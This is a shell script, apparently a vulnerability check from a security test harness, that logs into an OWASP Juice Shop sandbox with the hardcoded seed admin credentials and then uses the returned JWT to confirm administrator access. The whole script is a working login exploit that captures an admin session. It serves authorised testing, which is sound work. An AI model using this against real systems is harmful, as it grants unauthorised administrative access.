#!/bin/sh
# G13 — credenciais de seed fixas no codigo-fonte (data/datacreator.ts:9-12),
# recriadas a cada boot por createApp(): seq.sync({ force: true }) + datacreator()
# (server.ts:53-54). Qualquer pessoa com acesso ao repositorio publico conhece
# admin@juice-sh.op / admin123 e obtem sessao admin sem nenhuma outra falha.
# Login feito com JSON bem formado (sem SQLi) para provar que e a credencial em si.
set -u

BASE="${SANDBOX_BASE_URL:-}"
if [ -z "$BASE" ]; then
  echo "# PREP FAIL: SANDBOX_BASE_URL ausente"
  exit 2
fi

EMAIL='admin@juice-sh.op'
PASS='admin123'

echo "# POST $BASE/rest/user/login {\"email\":\"$EMAIL\",\"password\":\"$PASS\"}"
RESP="$(curl -s -w '\n%{http_code}' -X POST "$BASE/rest/user/login" \
  -H 'Content-Type: application/json' \
  --data "{\"email\":\"$EMAIL\",\"password\":\"$PASS\"}")"
CODE="$(printf '%s' "$RESP" | tail -n 1)"
BODY="$(printf '%s' "$RESP" | sed '$d')"
echo "# HTTP $CODE"
printf '%s\n' "$BODY" | cut -c1-200

if [ "$CODE" = "000" ] || [ -z "$CODE" ]; then
  echo "# PREP FAIL: aplicacao inacessivel"
  exit 2
fi

if [ "$CODE" = "401" ]; then
  echo "# defesa resistiu: credencial de seed fixa rejeitada"
  exit 3
fi

TOKEN="$(printf '%s' "$BODY" | jq -r '.authentication.token // empty' 2>/dev/null)"
if [ "$CODE" != "200" ] || [ -z "$TOKEN" ]; then
  echo "# PREP FAIL: resposta inesperada do login (HTTP $CODE, sem token)"
  exit 2
fi

echo "# GET $BASE/rest/user/whoami com Cookie: token=<jwt do login>"
WHO="$(curl -s "$BASE/rest/user/whoami" -H "Cookie: token=$TOKEN")"
echo "$WHO"
ROLE="$(printf '%s' "$WHO" | jq -r '.user.role // empty' 2>/dev/null)"
WEMAIL="$(printf '%s' "$WHO" | jq -r '.user.email // empty' 2>/dev/null)"

if [ "$ROLE" = "admin" ] && [ "$WEMAIL" = "$EMAIL" ]; then
  echo "# VULN: credencial hardcoded $EMAIL/$PASS do datacreator.ts autentica como role=admin"
  exit 0
fi

# whoami e so confirmacao; o login com a credencial fixa ja emitiu JWT da conta admin do seed
UMAIL="$(printf '%s' "$BODY" | jq -r '.authentication.umail // empty' 2>/dev/null)"
if [ "$UMAIL" = "$EMAIL" ]; then
  echo "# VULN: credencial hardcoded $EMAIL/$PASS do datacreator.ts aceita; JWT emitido para a conta admin do seed (whoami role='$ROLE')"
  exit 0
fi

echo "# PREP FAIL: login 200 mas umail='$UMAIL' diferente de $EMAIL"
exit 2
